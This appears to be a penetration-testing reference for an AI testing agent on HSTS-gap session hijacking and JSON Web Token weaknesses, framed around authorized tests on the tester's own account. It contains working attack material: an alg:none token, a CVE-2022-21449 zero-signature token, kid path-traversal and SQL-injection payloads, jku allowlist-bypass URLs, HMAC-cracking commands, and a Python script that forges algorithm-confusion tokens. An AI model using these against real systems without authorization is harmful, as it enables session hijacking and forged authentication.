# HSTS Gaps & JSON Web Tokens

## Session Hijacking via HSTS Gaps (WSTG-SESS-09)

For sites without **full** HSTS adoption (including subdomains), determine whether a network attacker can force cookie disclosure over plaintext HTTP.

Precondition, no HSTS: an on-path attacker triggers a request to the target over plain HTTP; a non-`Secure` cookie is sent in the clear before any redirect completes.

Precondition, **partial** HSTS (apex only, no `includeSubDomains`): session cookies issued with `Domain` set (shared across subdomains) attach to a forced HTTP request to any subdomain and leak, though the main domain is HSTS-protected.

```
Test procedure (needs two accounts, ideally two browsers/machines):
1. Log in as victim, reach a page with a privileged action.
2. Delete cookies that qualify for protection under the site's actual
   HSTS state (Secure-flagged cookies if no HSTS; Secure-flagged OR
   Domain-unset cookies if partial HSTS) — keep only what a network
   attacker could actually intercept.
3. Snapshot the remaining cookie jar.
4. Retry the privileged action — success means those remaining cookies
   alone are sufficient (this IS the exploitable set).
5. As attacker: fresh cookie jar, log in as attacker, write the victim's
   snapshotted cookies in, retry the same privileged action — success in
   the victim's actual account confirms hijacking is exploitable.
```
Remediation: full HSTS (`includeSubDomains`) on the apex, `Secure` on every session cookie, and `__Host-`/`__Secure-` prefixes (browser-enforced `Secure`).

## JSON Web Tokens (WSTG-SESS-10)

A JWS compact token is `BASE64URL(header).BASE64URL(payload).BASE64URL(signature)` (RFC 7515 §2): URL-safe alphabet (`-` and `_`, never `+` and `/`), `=` padding stripped. Header and payload are only *encoded*; security rests on the server validating the signature every time. (A five-segment token is a JWE: see `skill_ref('web-crypto', 'primitives')`.)

```bash
# Decode without validating (inspection only). Plain `base64 -d` fails on '-'/'_' and missing padding.
b64url() { local s=$(printf '%s' "$1" | tr '_-' '/+'); while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d; echo; }
IFS=. read -r H P S <<<"$TOKEN"; b64url "$H"; b64url "$P"
# or: /opt/tools/jwt_tool/venv/bin/python3 /opt/tools/jwt_tool/jwt_tool.py "$TOKEN"   (decodes and prints claims)
```
Re-encode forged segments the other way: `base64 -w0 | tr '+/' '-_' | tr -d '='`. A forged token that fails with a "malformed" error instead of a signature error usually means your encoding is wrong, not that the control held.

**Claims every verifier must check, each its own test** (change one thing at a time against a valid-token control): `exp`/`nbf` enforced server-side; `iss` equals the expected issuer; `aud` contains *this* service (a token minted for another client/API of the same issuer, from your own second account or app registration, must be rejected: this cross-service replay is the common miss in multi-tenant and microservice setups); `typ`/`crit` honored (an unknown `crit` parameter must be rejected, RFC 7515 §4.1.11). A token for the same user signed by a *different* trusted key (another tenant's JWKS, a staging key) is the same class.

**Statelessness checks**: after logout, password change or role removal on your own test account, replay the earlier access token. Staying valid until `exp` is expected only with short lifetimes (minutes) and revoked refresh tokens; report long-lived bearer JWTs that survive password change or account disable as a session-termination gap, after `web-session`'s logout (SESS-06) evidence. Password change is `destructive`: use your own test account and raise the gate first.

**Sender-constrained tokens (DPoP, RFC 9449)**: when `Authorization: DPoP <token>` plus a `DPoP:` proof header is in use, the proof JWT must carry `htm`/`htu` matching the request, a fresh `iat`, a unique `jti`, and `ath` (hash of the access token). With your own token, replay a captured proof on a different method/URL, replay it twice, and send the token as plain `Bearer`; acceptance of any means the binding is decorative.

**Payload inspection**: the payload is plaintext-equivalent; look for sensitive data (PII, internal IDs, roles) that shouldn't be client-visible. Verify `exp` is present and reasonable and that expired tokens are rejected server-side.

**Signature-verification bypass (most severe)** — libraries expose "decode" (no signature check, e.g. Node's `jwt.decode()`) and "verify" (`jwt.verify()`); if the app uses decode-only, **any** modified payload is accepted:
```
1. Change a claim in the payload (e.g. "is_admin": false → true).
2. Re-base64 just the payload segment, leave header+signature untouched.
3. Submit. If accepted, signature verification isn't happening at all.
```

**`alg: none`** — the JWT spec defines a no-signature algorithm:
```json
{"alg": "none", "typ": "JWT"}
```
Re-encode header+payload, drop the signature entirely but keep the
trailing period:
```
eyJhbGciOiAibm9uZSIsICJ0eXAiOiAiSldUIn0K.<payload_b64>.
```
Some implementations block `none` with a case-sensitive check: try `NoNe`/`None`/`NONE`.

**ECDSA "psychic signatures"** (CVE-2022-21449, unpatched Java 15-18): an
`ES256` JWS signature is **64 octets**, the 32-byte big-endian R followed by the
32-byte S (RFC 7518 §3.4).
Probe a vulnerable verifier with a tampered payload and R = S = 0: base64url-encode
64 zero bytes without padding (86 `A` characters):
```
eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.<tampered_payload>.AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```
Acceptance depends on the JDK and JWT library's validation path; compare a valid token
and an ordinary invalid signature as controls. `MAYCAQACAQA` encodes the eight-byte DER
sequence `30 06 02 01 00 02 01 00`, not a JWS signature: reserve that shape for direct
Java `Signature` API testing with DER-encoded ECDSA signatures, not JWT wire input.

**Weak HMAC secret cracking** (`HS256/384/512`, security is entirely the secret's strength). First grep the code/config you hold for a hardcoded or default secret (framework sample `.env`, docs, `secret`, `changeme`), which is faster and needs no gate. Offline cracking is the operator's `crack` gate (`rules/core.md` §2): `gate_request(kind="crack", target=<the token file as it stands in the command, e.g. /workspace/evidence/jwt.txt>, tried=<what you grepped and found>, next_step=<exact command, wordlist/rules, runtime cap, why>)`, then follow its reply (`rules/core.md` §2). Run one of these only after the operator approves that exact command:
```bash
hashcat -m 16500 jwt.txt wordlist.txt        # JWT (JWS HS256/384/512); the full token is the hash file
/opt/tools/jwt_tool/venv/bin/python3 /opt/tools/jwt_tool/jwt_tool.py "$TOKEN" -C -d wordlist.txt   # jwt_tool dictionary mode
printf '%s' "$TOKEN" > jwt.hash && /opt/tools/john/run/john --format=HMAC-SHA256 jwt.hash   # HS384, HS512: HMAC-SHA384, HMAC-SHA512
```
Proof of a cracked secret is a re-signed token the server accepts for a *claim change on your own test account*, not a forged admin token. Do not mint tokens for other users.

**RS/HS algorithm-confusion** — applies when the app expects a public-key
algorithm (`RSxxx`/`ESxxx`) but doesn't pin/verify which algorithm is
actually in use:
```bash
# If the JWT signing key is reused as the TLS cert's key (common mistake):
openssl s_client -connect <TARGET>:443 </dev/null 2>/dev/null | openssl x509 -pubkey -noout
# Or check a public JWKS endpoint:
curl -s https://<TARGET>/.well-known/jwks.json
```
If the app's verify call is naive (e.g. passes the same key variable to a function handling both RS and HS verification, as older `jsonwebtoken` versions did), sign a tampered token using the **public** key as an **HMAC secret** with `HS256` — a verifier that doesn't check `alg` against what it expects accepts it. Getting the exact key byte-for-byte (including whitespace/line-ending differences) is the main practical obstacle.

**No published key**: two different `RS256` tokens signed by the same RSA key (log in twice; same `kid`) give its
modulus. Save this as `rsa_n.py`; it needs only `python3` and `libgmp.so.10`:
```python
import base64, ctypes, hashlib, hmac, json, sys
G = ctypes.CDLL('libgmp.so.10'); G.__gmpz_get_str.restype = ctypes.c_char_p
def Z(h): z = ctypes.create_string_buffer(16); G.__gmpz_init_set_str(z, h.encode(), 16); return z
dec = lambda s: base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
enc = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def multiple(token, e):                      # sig^e - padded hash = a multiple of n
    signed, sig = token.rsplit('.', 1); sig = dec(sig)
    h = bytes.fromhex('3031300d060960864801650304020105000420') + hashlib.sha256(signed.encode()).digest()
    x = Z(sig.hex()); G.__gmpz_pow_ui(x, x, ctypes.c_ulong(e))
    G.__gmpz_sub(x, x, Z((b'\0\1' + b'\xff' * (len(sig) - len(h) - 3) + b'\0' + h).hex())); return x
def tlv(tag, v):
    n = len(v); size = bytes([n]) if n < 128 else bytes([129, n]) if n < 256 else b'\x82' + n.to_bytes(2, 'big')
    return bytes([tag]) + size + v
def num(i): return tlv(2, i.to_bytes(i.bit_length() // 8 + 1, 'big'))
def pem(name, der):
    b = base64.b64encode(der).decode(); lines = [b[i:i + 64] for i in range(0, len(b), 64)]
    return '\n'.join([f'-----BEGIN {name}-----', *lines, f'-----END {name}-----'])
t1, t2 = sys.argv[1:3]; head, body, _ = t1.split('.')
if len(sys.argv) > 3: body = enc(sys.argv[3].encode())
msg = enc(json.dumps({**json.loads(dec(head)), 'alg': 'HS256'}, separators=(',', ':')).encode()) + '.' + body
for e in (65537, 3):
    g = Z('0'); G.__gmpz_gcd(g, multiple(t1, e), multiple(t2, e)); n = int(G.__gmpz_get_str(None, 16, g), 16)
    for p in range(2, 10000):
        while n and n % p == 0: n //= p
    if n.bit_length() < 1000: continue       # wrong e, or two keys
    rsa = tlv(48, num(n) + num(e)); spki = tlv(48, bytes.fromhex('300d06092a864886f70d0101010500') + tlv(3, b'\0' + rsa))
    for name, der in (('PUBLIC KEY', spki), ('RSA PUBLIC KEY', rsa)):
        for end in ('\n', ''):
            sig = enc(hmac.new((pem(name, der) + end).encode(), msg.encode(), hashlib.sha256).digest())
            print(f'# e={e}, {n.bit_length()} bits, {name}, final newline: {bool(end)}\n{msg}.{sig}')
```
```
1. python3 rsa_n.py "$T1" "$T2" prints four HS256 tokens with T1's claims unchanged, one per PEM form.
   Allow a minute for a 2048-bit key, two for 4096. No output: the tokens come from two keys, or are not RS256.
2. Send each to a read of your own account while T1 is unexpired. Control: the same token with one character
   changed in the middle of its signature must be refused.
3. One accepted: the verifier takes the public key as HMAC secret, in that form. Run again with the claims JSON
   as third argument, one claim of your own account changed, and send the token printed for that form.
```
`RS384`/`RS512` need their own hash and DigestInfo prefix; `PS256` signatures are salted and give nothing.

**Attacker-supplied embedded key (`jwk`)**: the JWS header may embed the verification key directly (RFC 7515 §4.1.3). A verifier that trusts the embedded key rather than checking it against an approved list accepts a token signed with the attacker's own key. Version-check before deep-diving: Cisco `node-jose` before 0.11.0 is affected (CVE-2018-0114); `jwt_tool -X i` generates the embedded-key variant.

**Remote key headers (`jku`, `x5u`)**: `jku` points to a JWKS URL (§4.1.2), `x5u` to an X.509 chain URL (§4.1.5); `x5c` embeds the chain itself (§4.1.6). Two independent bugs live here: the server *fetches an attacker-chosen URL* (SSRF-class, provable without forging anything) and the server *trusts keys from it* (token forgery). Work in order and stop at the first grade you can prove:
```
1. Fetch only: set jku/x5u to a unique URL on the engagement's callback listener (OOB). A DNS/HTTP hit
   from the target proves server-side fetch from a token header. Control: same token without the header gives no hit.
   Route it as SSRF → skill_ref('web-injection-ssrf', 'detection-vectors').
2. Allowlist probe: if only trusted hosts are fetched, test how the check is written, one variant per request:
   https://trusted.example@<callback>/jwks.json            (userinfo)
   https://trusted.example.<callback>/jwks.json             (suffix/prefix match)
   https://<callback>/jwks.json#https://trusted.example/    (fragment) and ?x=trusted.example (query)
   https://trusted.example/<open-redirect-path>?to=https://<callback>/jwks.json   (redirect following)
   an upload/user-content path on the trusted host that you can write your own JWKS to.
3. Forge on your own test account: serve a JWKS (jku) or self-signed chain (x5u) containing a key pair you
   generated (`kid` matching the header), sign a token that changes ONE claim of your own identity, and send it.
   Accepted = signature trust is attacker-controlled. Controls: the unmodified valid token still works, the
   same token with the key set unreachable or the wrong `kid` is rejected, and a token signed by a key not in
   your JWKS is rejected (else the endpoint ignores signatures entirely: report that instead).
```
For `x5u`, the verifier must also chain the certificate to a trust anchor; a self-signed leaf accepted is the finding, a chain-valid certificate you cannot obtain is not testable. Tooling: `jwt_tool -X s -ju <your-jwks-url>` (spoofed JWKS for `jku`; there is no `x5u` mode, so craft that header by hand), Burp's JWT Editor extension (generate an RSA key, attach `jku`/`x5u`, serve the document from an exploit server or Collaborator), or a hand-built JWKS/chain from `openssl`. Confirm flags with `-h` on the installed version.

**`kid` (Key ID) header injection** — `kid` tells the server which key to
fetch; if that lookup isn't sanitized:
```json
// Path traversal to a known-empty file, then sign with an empty-string secret
{"alg": "HS256", "typ": "JWT", "kid": "../../../../../dev/null"}
```
```json
// SQL injection if kid feeds a DB lookup for the signing key
{"alg": "HS256", "typ": "JWT", "kid": "invalid-key' UNION SELECT 'attacker-controlled-key'--"}
```
Both let the attacker force the server to verify against a
known/attacker-chosen key, then sign a forged token with that same key.

Tools: hashcat (`-m 16500`), John the Ripper, jwt_tool (decode, tamper, `none`, embedded-key, jku/x5u, crack, claim fuzzing in one tool), Burp's JWT Editor and ZAP JWT add-ons. Prefer a maintained library check (`jwt.verify` with a pinned `algorithms` list) when reading source: `skill_ref('code-audit-languages', 'lang-node-ts')`.

### Severity of a JWT finding

Rate the demonstrated effect on the path that accepted the token, not the header trick alone
(`skill_ref('web-methodology', 'severity')`):

- **Critical:** a forged or modified token accepted on a privileged route — admin, internal or cross-tenant —
  including `alg: none`, decode-only verification, or attacker-chosen keys accepted there.
- **High:** a token accepted across contexts (audience confusion), a refresh token reused without rotation, or a stale
  access token that keeps working after logout, password change or account disable.
- **Medium:** claim tampering honoured on a low-privilege route; a long-lived bearer token that survives until
  `exp` only because no revocation exists.
- **Low:** a weak `nonce`/`state`/`acr`/`amr` check with no exploitable chain shown, or a header-hardening gap
  that no demonstrated attack uses.

## Next steps

- A forged or claim-modified token the server accepts (changed `is_admin`/role, `alg: none`, a signature made with a key the attacker chose) → `skill_ref('web-authz', 'access-control')` for what that identity can reach.
- A `kid` value that reaches a database lookup and changes the query's result → `skill_ref('web-injection-sqli', 'detection-bypass')` for the injection itself.
